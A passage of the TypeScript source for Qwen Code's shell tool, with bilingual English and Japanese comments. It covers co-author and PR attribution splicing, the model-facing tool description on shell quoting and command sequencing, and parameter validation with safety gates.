    // `addAttributionToPR`.
    // bash のシングルクォートはエスケープできないので、シングルクォートのメッセージ内のアポストロフィは
    // 「閉じる→エスケープ→開き直す」形式 `'\''` を使う（例: `git commit -m 'don'\''t'`）。内側の選択は
    // アポストロフィ以外の文字か、そのエスケープシーケンス全体のどちらかに一致するので、トレーラーは最初の内部
    // アポストロフィの後ではなく、本文の本当の末尾 — ユーザーの内容の後の「最後の」閉じ `'` — に入る。
    // `addAttributionToPR` の `bodySinglePattern` と同じ形。
    const singleQuotePattern = new RegExp(
      `(${FLAG_PREFIX})'((?:[^']|'\\\\'')*)'`,
      'g',
    );
    // Trim a trailing shell comment from the segment so an inert
    // `git commit -m "real" # -m "fake"` doesn't have `lastMatchOf`
    // pick the comment's `-m "fake"` and splice the trailer into the
    // comment (where bash discards it), leaving the actual commit
    // unattributed.
    // セグメント末尾のシェルコメントを取り除き、無効な `git commit -m "real" # -m "fake"` で `lastMatchOf` がコメント側の
    // `-m "fake"` を選んで、トレーラーを（bash が捨てる）コメントの中に差し込み、実際のコミットに帰属が付かない、
    // という事態を防ぐ。
    const fullSegment = command.slice(segmentRange.start, segmentRange.end);
    const commentStart = findUnquotedCommentStart(fullSegment);
    const segment =
      commentStart >= 0 ? fullSegment.slice(0, commentStart) : fullSegment;
    // Git concatenates multiple `-m` values with a blank line, so the
    // co-author trailer has to land in the *last* `-m` value to be
    // recognised by `git interpret-trailers`. matchAll → take the
    // last match (`lastMatchOf` is the shared helper).
    // git は複数の `-m` の値を空行でつなぐので、`git interpret-trailers` に co-author トレーラーとして認識させるには
    // 「最後の」`-m` の値に入れる必要がある。matchAll → 最後のマッチを取る（`lastMatchOf` が共有ヘルパー）。
    const doubleMatch = lastMatchOf(segment.matchAll(doubleQuotePattern));
    const singleMatch = lastMatchOf(segment.matchAll(singleQuotePattern));

    // Pick whichever match appears LAST in the segment, regardless of
    // quote style — but reject any candidate that's nested inside the
    // other's range. For `git commit -m "docs mention -m 'flag'"` the
    // single-quoted `-m 'flag'` lives INSIDE the double-quoted real
    // message; without the nesting check the later (inner) `-m` would
    // win and the trailer would be spliced into the body text.
    // クォート形式に関係なくセグメント内で「最後に」現れるマッチを選ぶ — ただし相手の範囲内に入れ子になった候補は
    // 除外する。`git commit -m "docs mention -m 'flag'"` では、シングルクォートの `-m 'flag'` はダブルクォートの本当の
    // メッセージの「内側」にある。入れ子判定が無いと後ろ（内側）の `-m` が勝ち、トレーラーが本文テキストに差し込まれる。
    const picked = pickOuterLastMatch(doubleMatch, singleMatch);
    const match = picked.match;
    const quote = picked.isDouble ? '"' : "'";

    // Escape the configured name/email for the surrounding quote
    // style — has to follow the actually-selected match.
    // 設定された名前/メールアドレスを、囲んでいるクォート形式に合わせてエスケープする — 実際に選ばれたマッチに従う必要がある。
    const escape = picked.isDouble
      ? escapeForBashDoubleQuote
      : escapeForBashSingleQuote;
    const escapedName = escape(gitCoAuthorSettings.name ?? '');
    const escapedEmail = escape(gitCoAuthorSettings.email ?? '');
    const coAuthor = `\n\nCo-authored-by: ${escapedName} <${escapedEmail}>`;

    if (match) {
      const [fullMatch, prefix, existingMessage] = match;

      // Bail on `$(...)` command substitution inside the captured
      // body: our regex's `(?:[^"\\]|\\.)*` body group stops at the
      // first interior `"`, so a heredoc-style
      // `git commit -m "$(cat <<'HEREDOC' ... HEREDOC)"` (which the
      // tool description recommends for multi-line messages) would
      // be matched only up to the first inner `"`, then the trailer
      // would be spliced into the middle of the command
      // substitution and break the shell command. Recognising
      // `$(` is enough — if it's there we can't safely rewrite
      // without a real shell parser.
      //
      // We do NOT bail on a bare backtick: while `\`cmd "with" quotes\``
      // suffers the same regex-truncation bug, the common markdown-
      // style `\`func()\`` in a commit body has no inner `"` and works
      // fine. Bailing on any backtick would lose attribution for the
      // common case to defend against a near-zero-traffic pathological
      // case where the user typed raw backticks INSIDE a double-quoted
      // body and put inner double-quotes inside the backtick span.
      // bash itself would interpret that as command substitution
      // anyway — almost certainly a user error rather than a real
      // commit message — so the rewrite is at most one of several
      // things that go wrong.
      //
      // 日本語
      // 取り込んだ本文内に `$(...)` のコマンド置換があれば断念する: 正規表現の本文グループ `(?:[^"\\]|\\.)*` は最初の
      // 内部の `"` で止まるので、ヒアドキュメント形式の `git commit -m "$(cat <<'HEREDOC' ... HEREDOC)"`（複数行
      // メッセージ用にツール説明文が推奨している書き方）は最初の内側の `"` までしか一致せず、トレーラーがコマンド置換の
      // 途中に差し込まれてシェルコマンドが壊れる。`$(` を認識すれば十分 — それがあると、本物のシェルパーサー無しでは
      // 安全に書き換えられない。
      //
      // 単独のバッククォートでは断念「しない」: `\`cmd "with" quotes\`` も同じ正規表現の途切れの問題を抱えるが、
      // コミット本文によくある Markdown 風の `\`func()\`` は内部に `"` を持たず問題なく動く。バッククォートがあるだけで
      // 断念すると、よくあるケースの帰属を失うことになり、守る相手はユーザーがダブルクォートの本文の中に生の
      // バッククォートを書き、さらにその中にダブルクォートを入れるという、ほぼ発生しない異常ケースにすぎない。
      // bash 自身もそれをコマンド置換として解釈する — ほぼ確実に本当のコミットメッセージではなくユーザーの誤り — ので、
      // 書き換えはせいぜい複数の不具合の 1 つにすぎない。
      if (existingMessage.includes('$(')) {
        return command;
      }

      const newMessage = existingMessage + coAuthor;
      const replacement = prefix + quote + newMessage + quote;

      // Splice the modified segment back into the original command,
      // preserving everything outside the commit segment exactly as
      // the caller had it.
      // 変更したセグメントを元のコマンドに差し戻す。コミットのセグメント外は呼び出し側が渡したとおりに保つ。
      // 【補足】match.index はセグメント内の位置なので、segmentRange.start を足して元のコマンド上の位置に変換する。
      const matchStart = (match.index ?? 0) + segmentRange.start;
      if (matchStart >= segmentRange.start) {
        return (
          command.slice(0, matchStart) +
          replacement +
          command.slice(matchStart + fullMatch.length)
        );
      }
    }

    // If no -m flag found, the command might open an editor
    // In this case, we can't easily modify it, so return as-is
    // -m フラグが見つからない場合、コマンドはエディタを開く可能性がある。
    // その場合は簡単に書き換えられないので、そのまま返す。
    return command;
  }

  /**
   * Detect `gh pr create` commands and append AI attribution text to the
   * PR body. Format: "Generated with Qwen Code (N-shotted by Qwen-Coder)"
   * when at least one user prompt has been recorded since the last commit;
   * otherwise just "Generated with Qwen Code".
   *
   * Skipped on Windows: the appended text relies on bash quote-escape
   * conventions (`\$`, `'\''`) that cmd.exe and PowerShell don't honor,
   * so on those shells our injection could either break the user-approved
   * `gh pr create` command or be evaluated as command substitution.
   * Losing PR attribution on Windows is an acceptable trade for safety.
   *
   * 日本語
   * `gh pr create` コマンドを検出し、PR 本文に AI の帰属テキストを追記する。形式は、前回のコミット以降にユーザーの
   * プロンプトが 1 つ以上記録されていれば "Generated with Qwen Code (N-shotted by Qwen-Coder)"、そうでなければ
   * 単に "Generated with Qwen Code"。
   *
   * Windows ではスキップする: 追記するテキストは cmd.exe や PowerShell が解釈しない bash のクォート・エスケープの
   * 約束事（`\$`、`'\''`）に依存しているので、それらのシェルでは注入によってユーザーが承認した `gh pr create` コマンドが
   * 壊れるか、コマンド置換として評価されうる。Windows で PR の帰属を失うのは、安全のための許容できるトレードオフである。
   * 【注意: 実装との差異】実装は OS ではなくシェル種別で判定しており（下のガード参照）、Windows でも Git Bash
   * （shell が 'bash'）なら帰属を付ける。
   * 【補足】N（shots）は CommitAttributionService.getPromptsSinceLastCommit() の値で、前回コミット以降の
   * ユーザープロンプト数。
   */
  private addAttributionToPR(command: string): string {
    // Shell-aware detection — a raw regex would falsely match quoted
    // text such as `echo "gh pr create --body \"x\""` and rewrite a
    // command that wasn't actually creating a PR.
    // シェルの文法を考慮した検出 — 生の正規表現だと `echo "gh pr create --body \"x\""` のようなクォート内の
    // テキストに誤って一致し、実際には PR を作らないコマンドを書き換えてしまう。
    const ghSegment = findGhPrCreateSegment(command);
    if (!ghSegment) {
      return command;
    }

    // Gate on shell type rather than OS platform: bash escaping is
    // invalid under cmd/PowerShell but works fine under Windows +
    // Git Bash, which `getShellConfiguration()` reports as `'bash'`.
    // OS ではなくシェル種別でゲートする: bash のエスケープは cmd/PowerShell では無効だが、Windows + Git Bash
    // （`getShellConfiguration()` が `'bash'` と報告する）では問題なく動く。
    if (getShellConfiguration().shell !== 'bash') {
      return command;
    }

    const gitCoAuthorSettings = this.config.getGitCoAuthor();
    if (!gitCoAuthorSettings.pr) {
      return command;
    }

    const attributionService = CommitAttributionService.getInstance();
    const shots = attributionService.getPromptsSinceLastCommit();
    const generator = gitCoAuthorSettings.name ?? 'Qwen-Coder';

    const attribution =
      shots > 0
        ? `\n\nGenerated with Qwen Code (${shots}-shotted by ${generator})`
        : `\n\nGenerated with Qwen Code`;

    // Match both the long form `--body` and the short alias `-b`
    // (documented in `gh pr create --help`), with either space or
    // `=` separator: `--body "..."`, `--body="..."`, `-b "..."`,
    // `-b="..."`. Inner alternation is non-capturing so the existing
    // `[full, prefix, body]` destructure stays intact.
    //
    // Run the regex against just the gh segment, NOT the full
    // command. Otherwise a compound like
    // `curl -b "session=abc" && gh pr create --body "summary"` would
    // have the body regex match `curl`'s `-b` cookie flag and inject
    // attribution into the cookie value, corrupting the curl call.
    //
    // 日本語
    // 長い形式 `--body` と短い別名 `-b`（`gh pr create --help` に記載）の両方に、空白または `=` 区切りで一致させる:
    // `--body "..."`、`--body="..."`、`-b "..."`、`-b="..."`。内側の選択は非キャプチャなので、既存の
    // `[full, prefix, body]` の分割代入はそのまま保たれる。
    //
    // 正規表現はコマンド全体ではなく gh のセグメントだけに適用する。そうしないと
    // `curl -b "session=abc" && gh pr create --body "summary"` のような複合コマンドで、本文の正規表現が `curl` の
    // `-b`（Cookie 指定フラグ）に一致し、Cookie の値に帰属情報を注入して curl の呼び出しを壊してしまう。
    const BODY_FLAG = `(?:--body|-b)[\\s=]+`;
    const bodyDoublePattern = new RegExp(
      `(${BODY_FLAG})"((?:[^"\\\\]|\\\\.)*)"`,
      'g',
    );
    // Bash apostrophes inside a single-quoted body use the
    // close-escape-reopen form `'\''`. The inner alternation matches
    // either a non-apostrophe character or that escape sequence as a
    // whole, so the trailer lands at the true end of the body rather
    // than after only the first quoted segment.
    // シングルクォートの本文内の bash のアポストロフィは「閉じる→エスケープ→開き直す」形式 `'\''` を使う。内側の選択は
    // アポストロフィ以外の文字か、そのエスケープシーケンス全体に一致するので、トレーラーは最初のクォート区間の後ではなく
    // 本文の本当の末尾に入る。
    const bodySinglePattern = new RegExp(
      `(${BODY_FLAG})'((?:[^']|'\\\\'')*)'`,
      'g',
    );
    // Trim a trailing shell comment off the segment for the same
    // reason as addCoAuthorToGitCommit — `gh pr create --body "real"
    // # --body "fake"` would otherwise let `lastMatchOf` pick the
    // comment's `--body "fake"` and inject attribution into a `--body`
    // flag bash discards.
    // addCoAuthorToGitCommit と同じ理由でセグメント末尾のシェルコメントを取り除く — そうしないと
    // `gh pr create --body "real" # --body "fake"` で `lastMatchOf` がコメント側の `--body "fake"` を選び、bash が
    // 捨てる `--body` フラグに帰属情報を注入してしまう。
    const fullSegment = command.slice(ghSegment.start, ghSegment.end);
    const commentStart = findUnquotedCommentStart(fullSegment);
    const segment =
      commentStart >= 0 ? fullSegment.slice(0, commentStart) : fullSegment;
    // gh ignores all but the last `--body`/`-b` flag, so the trailer
    // has to land in the final occurrence to actually appear in the PR.
    // matchAll → take the last match for each quote style, then pick
    // whichever sits later in the segment (mirrors addCoAuthorToGitCommit;
    // shares the `lastMatchOf` helper).
    // gh は最後の `--body`/`-b` フラグ以外を無視するので、トレーラーを実際に PR に表示させるには最後の出現箇所に
    // 入れる必要がある。matchAll → クォート形式ごとに最後のマッチを取り、セグメント内でより後ろにある方を選ぶ
    // （addCoAuthorToGitCommit と同じ。`lastMatchOf` ヘルパーを共有）。
    const bodyDoubleMatch = lastMatchOf(segment.matchAll(bodyDoublePattern));
    const bodySingleMatch = lastMatchOf(segment.matchAll(bodySinglePattern));
    // Pick whichever match appears LAST in the segment, regardless of
    // quote style — but reject any candidate that's nested inside the
    // other's range. For `gh pr create --body "docs mention -b 'flag'"`
    // the inner `-b 'flag'` is INSIDE the outer `--body "..."`; without
    // a nesting check the inner (later) `-b` would win and the trailer
    // would be spliced into the body text rather than appended after it.
    // Shared with addCoAuthorToGitCommit via `pickOuterLastMatch`.
    // クォート形式に関係なくセグメント内で「最後に」現れるマッチを選ぶ — ただし相手の範囲内に入れ子になった候補は
    // 除外する。`gh pr create --body "docs mention -b 'flag'"` では内側の `-b 'flag'` が外側の `--body "..."` の
    // 「内側」にある。入れ子判定が無いと内側（後ろ）の `-b` が勝ち、トレーラーが本文の後ろではなく本文テキストの中に
    // 差し込まれる。`pickOuterLastMatch` で addCoAuthorToGitCommit と共有している。
    const pickedBody = pickOuterLastMatch(bodyDoubleMatch, bodySingleMatch);
    const bodyMatch = pickedBody.match;
    const bodyQuote = pickedBody.isDouble ? '"' : "'";

    if (bodyMatch) {
      const [fullMatch, prefix, existingBody] = bodyMatch;
      // Same `$(...)` bailout as addCoAuthorToGitCommit: a heredoc-
      // style body (`gh pr create --body "$(cat <<'EOF' ... EOF)"`)
      // contains nested `"` that our regex's `(?:[^"\\]|\\.)*` body
      // group can't span — the match would terminate at the first
      // interior quote and the splice would land mid-substitution,
      // corrupting the user-approved command.
      // addCoAuthorToGitCommit と同じ `$(...)` での断念: ヒアドキュメント形式の本文
      // （`gh pr create --body "$(cat <<'EOF' ... EOF)"`）は入れ子の `"` を含み、正規表現の本文グループ
      // `(?:[^"\\]|\\.)*` はそれをまたげない — マッチは最初の内部のクォートで終わり、差し込みがコマンド置換の途中に
      // 入って、ユーザーが承認したコマンドを壊してしまう。
      if (existingBody.includes('$(')) {
        return command;
      }
      // Escape the appended text for the surrounding quote style.
      // Without this, a configured generator name containing `"`, `$`, a
      // backtick, or `'` would either break the user-approved `gh pr
      // create` command or, worse, be interpreted as command substitution.
      // 追記するテキストを、囲んでいるクォート形式に合わせてエスケープする。これが無いと、設定された generator 名に
      // `"`、`$`、バッククォート、`'` が含まれる場合、ユーザーが承認した `gh pr create` コマンドを壊すか、さらに悪いことに
      // コマンド置換として解釈されてしまう。
      const escapedAttribution = pickedBody.isDouble
        ? escapeForBashDoubleQuote(attribution)
        : escapeForBashSingleQuote(attribution);
      const newBody = existingBody + escapedAttribution;
      // Splice the modified segment back into the original command,
      // offsetting the in-segment match index by the segment start.
      // 変更したセグメントを元のコマンドに差し戻す。セグメント内のマッチ位置にセグメントの開始位置を足して補正する。
      const idx = (bodyMatch.index ?? 0) + ghSegment.start;
      if (idx >= ghSegment.start) {
        const replacement = prefix + bodyQuote + newBody + bodyQuote;
        return (
          command.slice(0, idx) +
          replacement +
          command.slice(idx + fullMatch.length)
        );
      }
    }

    // Reached here means: `gh pr create`/`gh pr new` was detected,
    // `gitCoAuthor.pr` is enabled, but the regex found no inline
    // `--body`/`-b` to splice the attribution into. Common causes
    // are `--body-file <path>`, `--fill` (uses commit messages as
    // body), or just bare `gh pr create` (opens an editor). The
    // command runs as the user typed it; we just don't add the
    // attribution line. Surface this as a debug warning so a user
    // wondering "why isn't my PR getting the trailer?" can see the
    // skip in `QWEN_DEBUG_LOG_FILE`. Inline-body rewriting is the
    // only safe automatic path — `--body-file` would require us to
    // mutate the user's file on disk; `--fill` and editor flows
    // have no body in argv at all.
    //
    // 日本語
    // ここに来たということは: `gh pr create`/`gh pr new` を検出し、`gitCoAuthor.pr` も有効だが、帰属情報を差し込む
    // インラインの `--body`/`-b` が正規表現で見つからなかった。よくある原因は `--body-file <path>`、`--fill`（コミット
    // メッセージを本文に使う）、または素の `gh pr create`（エディタを開く）。コマンドはユーザーが入力したとおりに
    // 実行され、帰属行を追加しないだけである。「なぜ PR にトレーラーが付かないのか」と疑問に思ったユーザーが
    // `QWEN_DEBUG_LOG_FILE` でスキップを確認できるよう、デバッグ警告として出す。安全に自動化できるのはインライン本文の
    // 書き換えだけ — `--body-file` だとディスク上のユーザーのファイルを書き換える必要があり、`--fill` やエディタの流れでは
    // そもそも argv に本文が無い。
    debugLogger.warn(
      'addAttributionToPR: gh pr create detected but no inline ' +
        '`--body`/`-b` argument found to append attribution to ' +
        '(--body-file / --fill / editor flows are unsupported); ' +
        'PR will be created without the AI attribution line. ' +
        'Pass `--body "..."` inline to enable automatic attribution.',
    );
    return command;
  }
}

// 【補足】ここから下はツール説明文（LLM に渡すツール定義の description）の生成関数群と ShellTool クラス。
// getShellExecutionWrapper は「bash -c <command>」のような実行形式の表示文字列を返す。
function getShellExecutionWrapper(
  shellConfiguration = getShellConfiguration(),
): string {
  const executable = getShellDisplayName(shellConfiguration);
  return `${executable} ${shellConfiguration.argsPrefix.join(' ')} <command>`;
}

// 【補足】シェル種別（bash / powershell / cmd）ごとの、引数のクォートと特殊文字の扱いに関するモデル向け案内文を返す。
// default 分岐の `const _exhaustive: never = shell` は網羅性チェック: ShellType に新しい値が追加されて case が
// 漏れると、never 型に代入できずコンパイルエラーになる（Java の switch 式の網羅性チェックに近い）。
function getShellQuotingGuidance(shell: ShellType): string {
  switch (shell) {
    case 'bash':
      return `- **Shell argument quoting and special characters**: The active shell is Bash. When passing arguments that contain special characters (parentheses \`()\`, backticks \`\`\`\`, dollar signs \`$\`, backslashes \`\\\`, semicolons \`;\`, pipes \`|\`, angle brackets \`<>\`, ampersands \`&\`, exclamation marks \`!\`, etc.), you MUST ensure they are properly quoted to prevent Bash from misinterpreting them as shell syntax:
  - **Single quotes** \`'...'\` pass everything literally, but cannot contain a literal single quote.
  - **ANSI-C quoting** \`$'...'\` supports escape sequences (e.g. \`\\n\` for newline, \`\\'\` for single quote) and is the safest approach for multi-line strings or strings with single quotes.
  - **Heredoc** is the most robust approach for large, multi-line text with mixed quotes:
    \`\`\`bash
    gh pr create --title "My Title" --body "$(cat <<'HEREDOC'
    Multi-line body with (parentheses), \`backticks\`, and 'single-quotes'.
    HEREDOC
    )"
    \`\`\`
  - NEVER use unescaped single quotes inside single-quoted strings (e.g. \`'it\\'s'\` is wrong; use \`$'it\\'s'\` or \`"it's"\` instead).
  - If unsure, prefer double-quoting arguments and escape inner double-quotes as \`\\"\`.`;
    case 'powershell':
      return `- **Shell argument quoting and special characters**: The active shell is PowerShell. When passing arguments that contain special characters (parentheses \`()\`, backticks \`\`\`\`, dollar signs \`$\`, backslashes \`\\\`, semicolons \`;\`, pipes \`|\`, angle brackets \`<>\`, ampersands \`&\`, exclamation marks \`!\`, etc.), you MUST ensure they are properly quoted to prevent PowerShell from misinterpreting them as shell syntax:
  - **Single quotes** \`'...'\` pass everything literally. To include a literal single quote, double it (e.g. \`'it''s'\`).
  - **Double quotes** \`"..."\` expand variables and subexpressions; use them only when that expansion is intended.
  - Escape PowerShell metacharacters with the backtick escape character when they must be literal.
  - For large, multi-line text, prefer a single-quoted here-string (\`@' ... '@\`) so content is not interpolated.
  - Do NOT use Bash-only forms such as ANSI-C quoting (\`$'...'\`) or Bash heredocs.`;
    case 'cmd':
      return `- **Shell argument quoting and special characters**: The active shell is cmd.exe. When passing arguments that contain special characters (parentheses \`()\`, backticks \`\`\`\`, dollar signs \`$\`, backslashes \`\\\`, semicolons \`;\`, pipes \`|\`, angle brackets \`<>\`, ampersands \`&\`, exclamation marks \`!\`, etc.), you MUST ensure they are properly quoted to prevent cmd.exe from misinterpreting them as shell syntax:
  - Use double quotes around arguments that contain spaces or metacharacters.
  - Escape literal cmd.exe metacharacters such as \`&\`, \`|\`, \`<\`, \`>\`, and \`^\` with caret (\`^\`).
  - Single quotes do not quote arguments in cmd.exe.
  - Be careful with \`%VAR%\` environment-variable expansion; avoid literal \`%...%\` unless expansion is intended.
  - Do NOT use Bash-only forms such as ANSI-C quoting (\`$'...'\`) or Bash heredocs.`;
    default: {
      const _exhaustive: never = shell;
      return _exhaustive;
    }
  }
}

// 【補足】複数コマンドの連結方法（&&、;、& など）に関するシェル別の案内文を返す。引数は ShellConfiguration の
// 分割代入。PowerShell は、`&&` を使える pwsh（PowerShell 7 以降）と、使えない Windows PowerShell で文面を分ける。
function getShellCommandSequencingGuidance({
  executable,
  shell,
}: ShellConfiguration): string {
  const independentGuidance =
    '- If the commands are independent and can run in parallel, make multiple run_shell_command tool calls in a single message.';

  switch (shell) {
    case 'bash':
      return `- When issuing multiple commands:
  ${independentGuidance}
  - If the commands depend on each other and must run sequentially, use a single run_shell_command call with '&&' to chain them together (e.g., \`git add . && git commit -m "message" && git push\`).
  - Use ';' only when you need to run commands sequentially but don't care if earlier commands fail.
  - DO NOT use newlines to separate commands (newlines are ok in quoted strings).`;
    case 'cmd':
      return `- When issuing multiple commands:
  ${independentGuidance}
  - If the commands depend on each other and must run sequentially, use a single run_shell_command call with '&&' to chain them together (e.g., \`git add . && git commit -m "message" && git push\`).
  - Use '&' only when you need to run commands sequentially but don't care if earlier commands fail.
  - DO NOT use ';' or newlines to separate commands in cmd.exe.`;
    case 'powershell': {
      if (
        getShellDisplayName({ executable, argsPrefix: [], shell }) ===
        'pwsh.exe'
      ) {
        return `- When issuing multiple commands:
  ${independentGuidance}
  - If the commands depend on each other and must run sequentially, use a single run_shell_command call with '&&' to chain them together (e.g., \`git add . && git commit -m "message" && git push\`).
  - Use ';' only when you need to run commands sequentially but don't care if earlier commands fail.
  - DO NOT use newlines to separate commands (newlines are ok in quoted strings).`;
      }

      return `- When issuing multiple commands:
  ${independentGuidance}
  - Windows PowerShell does not support '&&'. If commands must run sequentially and stop on failure, use explicit PowerShell control flow (for example, check \`$LASTEXITCODE\` before running the next external command) or run the next command only after seeing the previous run_shell_command result.
  - Use ';' only when you need to run commands sequentially but don't care if earlier commands fail.
  - DO NOT use newlines to separate commands (newlines are ok in quoted strings).`;
    }
    default: {
      const _exhaustive: never = shell;
      return _exhaustive;
    }
  }
}

// 【補足】run_shell_command ツールの説明文（モデルが読むプロンプトの一部）を組み立てる。専用ツール
// （Glob/Grep/ReadFile/Edit/WriteFile）を優先すること、タイムアウト、クォート、コマンド連結、
// バックグラウンド実行の使い分け、プロセス停止の注意などを含む。Windows 以外ではプロセスグループの説明も加える。
function getShellToolDescription(
  shellConfiguration: ShellConfiguration,
): string {
  const executionWrapper = getShellExecutionWrapper(shellConfiguration);
  const isWindows = os.platform() === 'win32';
  const processGroupNote = isWindows
    ? ''
    : '\n  - Command is executed as a subprocess that leads its own process group. Command process group can be terminated as `kill -- -PGID` or signaled as `kill -s SIGNAL -- -PGID`.';
  const processStopNote =
    '\n  - To stop a background command started by this tool, use `task_stop` when a task id is available. Do not use broad process-name kills such as `kill $(pgrep node)`, `pkill node`, or `killall node`; use a specific PID or process group id where supported.';

  return `Executes a given shell command (as \`${executionWrapper}\`) in a subprocess with optional timeout, ensuring proper handling and security measures.

IMPORTANT: This tool is for terminal operations like git, npm, docker, etc. DO NOT use it for file operations (reading, writing, editing, searching, finding files) - use the specialized tools for this instead.

**Usage notes**:
- You can specify an optional timeout in milliseconds (up to 600000ms / 10 minutes). If not specified, commands will timeout after 120000ms (2 minutes). For longer commands, use \`is_background: true\` and observe the managed task instead of passing a larger timeout.

- Avoid using run_shell_command with the \`find\`, \`grep\`, \`cat\`, \`head\`, \`tail\`, \`sed\`, \`awk\`, or \`echo\` commands, unless explicitly instructed or when these commands are truly necessary for the task. Instead, always prefer using the dedicated tools for these commands:
  - File search: Use ${ToolNames.GLOB} (NOT find or ls)
  - Content search: Use ${ToolNames.GREP} (NOT grep or rg)
  - Read files: Use ${ToolNames.READ_FILE} (NOT cat/head/tail)
  - Edit files: Use ${ToolNames.EDIT} (NOT sed/awk)
  - Write files: Use ${ToolNames.WRITE_FILE} (NOT echo >/cat <<EOF)
  - Communication: Output text directly (NOT echo/printf)
${getShellQuotingGuidance(shellConfiguration.shell)}
${getShellCommandSequencingGuidance(shellConfiguration)}
- Try to maintain your current working directory throughout the session by using absolute paths and avoiding usage of \`cd\`. You may use \`cd\` if the User explicitly requests it.
  <good-example>
  pytest /foo/bar/tests
  </good-example>
  <bad-example>
  cd /foo/bar && pytest tests
  </bad-example>

**Background vs Foreground Execution:**
- You should decide whether commands should run in background or foreground based on their nature:
- Use background execution (is_background: true) for:
  - Long-running development servers: \`npm run start\`, \`npm run dev\`, \`yarn dev\`, \`bun run start\`
  - Build watchers: \`npm run watch\`, \`webpack --watch\`
  - Database servers: \`mongod\`, \`mysql\`, \`redis-server\`
  - Web servers: \`python -m http.server\`, \`php -S localhost:8000\`
  - Any command expected to run indefinitely until manually stopped
${processGroupNote}${processStopNote}
- Use foreground execution (the default) for commands that finish on their own, such as builds, installs, git operations, and test runs.
`;
}

// 【補足】パラメータ `command` の JSON スキーマ上の説明文を、使用中のシェルに合わせて返す。
function getCommandDescription(shellConfiguration: ShellConfiguration): string {
  const executionWrapper = getShellExecutionWrapper(shellConfiguration);
  switch (shellConfiguration.shell) {
    case 'cmd':
      return `Exact cmd.exe command to execute as \`${executionWrapper}\``;
    case 'powershell':
      return `Exact PowerShell command to execute as \`${executionWrapper}\``;
    case 'bash':
      return `Exact bash command to execute as \`${executionWrapper}\``;
    default: {
      const _exhaustive: never = shellConfiguration.shell;
      return _exhaustive;
    }
  }
}

// 【補足】シェルツールの「宣言」側クラス。ツール名・表示名・説明文・パラメータの JSON スキーマを基底クラス
// BaseDeclarativeTool に渡し、LLM へのツール定義として公開する。呼び出しごとに validateToolParamValues で
// パラメータを検証し、createInvocation で ShellToolInvocation（実行の本体）を生成する。
// packages/core/src/config/config.ts のツール登録処理や services/local-execution-environment.ts で new される。
export class ShellTool extends BaseDeclarativeTool<
  ShellToolParams,
  ToolResult
> {
  static Name: string = ToolNames.SHELL;

  // 【補足】出力の最大文字数（getter）。execute() 内の切り詰め予算と一致させる。
  override get maxOutputChars(): number {
    return getShellOutputThreshold(this.config);
  }

  // 【補足】`private readonly config: Config` はコンストラクタ引数をそのままフィールドにする TypeScript の
  // 「パラメータプロパティ」構文。SSH 実行環境では、リモート側は常に bash -c で実行する前提でシェル設定を固定する。
  constructor(private readonly config: Config) {
    const shellConfiguration: ShellConfiguration =
      config.getExecutionEnvironment?.() instanceof SshExecutionEnvironment
        ? { executable: 'bash', argsPrefix: ['-c'], shell: 'bash' }
        : getShellConfiguration();
    super(
      ShellTool.Name,
      ToolDisplayNames.SHELL,
      getShellToolDescription(shellConfiguration),
      Kind.Execute,
      {
        type: 'object',
        properties: {
          command: {
            type: 'string',
            description: getCommandDescription(shellConfiguration),
          },
          is_background: {
            type: 'boolean',
            description:
              'Optional: Whether to run the command in background. If not specified, defaults to false (foreground execution). Explicitly set to true for long-running processes like development servers, watchers, or daemons that should continue running without blocking further commands.',
          },
          timeout: {
            type: 'integer',
            minimum: 1,
            maximum: 600000,
            description: 'Optional timeout in milliseconds (max 600000)',
          },
          description: {
            type: 'string',
            description:
              'Brief description of the command for the user. Be specific and concise. Ideally a single sentence. Can be up to 3 sentences for clarity. No line breaks.',
          },
          directory: {
            type: 'string',
            description:
              '(OPTIONAL) The absolute path of the directory to run the command in. If not provided, the project root directory is used. Must already exist. A directory outside the workspace requires approval.',
          },
        },
        required: ['command'],
      },
      false, // output is not markdown （出力は Markdown ではない）
      true, // output can be updated （出力は実行中に更新されうる）
    );
  }

  // 【補足】パラメータ検証。エラーメッセージ文字列を返すと呼び出しは拒否され、null なら有効。
  protected override validateToolParamValues(
    params: ShellToolParams,
  ): string | null {
    // NOTE: Permission checks (read-only detection, PM rules) are handled at
    // L3 (getDefaultPermission) and L4 (PM override) in coreToolScheduler.
    // This method handles parameter validation plus non-overridable shell
    // safety gates that must run before auto/YOLO execution.
    //
    // 日本語
    // 注: 権限チェック（読み取り専用の判定、PermissionManager のルール）は coreToolScheduler の L3（getDefaultPermission）と
    // L4（PermissionManager による上書き）で行う。このメソッドはパラメータ検証に加えて、auto/YOLO 実行の前に必ず通す
    // 上書き不可能なシェルの安全ゲートを担当する。
    // 【補足】主な安全ゲート: 空コマンド、自分自身（CLI プロセス）を kill するコマンド、is_background と末尾 `&` の併用、
    // コマンドルートを特定できないもの、タイムアウトの範囲（1〜600000ms の整数）、相対パスやユーザースキル
    // ディレクトリ内の directory、サンドボックス外の directory、フォアグラウンドでの 2 秒以上の sleep。
    if (!params.command.trim()) {
      return 'Command cannot be empty.';
    }
    const strippedCommand = stripShellWrapper(params.command);
    if (detectSelfKillCommand(params.command)) {
      return SHELL_SELF_KILL_REJECTION;
    }
    if (
      params.is_background &&
      hasTopLevelTrailingBackgroundOperator(strippedCommand)
    ) {
      return 'Background shell commands must not end with a bare "&". Remove the trailing "&" and rely on is_background: true instead.';
    }
    if (getCommandRoots(params.command).length === 0) {
      return 'Could not identify command root to obtain permission from user.';
    }
    if (params.timeout !== undefined) {
      if (
        typeof params.timeout !== 'number' ||
        !Number.isInteger(params.timeout)
      ) {
        return 'Timeout must be an integer number of milliseconds.';
      }
      if (params.timeout <= 0) {
        return 'Timeout must be a positive number.';
      }
      if (params.timeout > 600000) {
        return 'Timeout cannot exceed 600000ms (10 minutes).';
      }
    }
    if (params.directory) {
      if (!path.isAbsolute(params.directory)) {
        return 'Directory must be an absolute path.';
      }

      const userSkillsDirs = this.config.storage.getUserSkillsDirs();
      const resolvedDirectoryPath = path.resolve(params.directory);
      const isWithinUserSkills = isSubpaths(
        userSkillsDirs,
        resolvedDirectoryPath,
      );
      if (isWithinUserSkills) {
        return `Explicitly running shell commands from within the user skills directory is not allowed. Please use absolute paths for command parameter instead.`;
      }

      // The sandbox refuses any other cwd at run time, so reject now rather
      // than ask for approval of a command that cannot start.
      // サンドボックスは実行時に（ワークスペース外などの）それ以外の cwd を拒否するので、起動できないコマンドの承認を
      // 求めるのではなく、ここで拒否する。
      const sandbox = this.config.getShellExecutionSandbox?.();
      if (sandbox) {
        try {
          assertShellSandboxCwd(sandbox, params.directory);
        } catch {
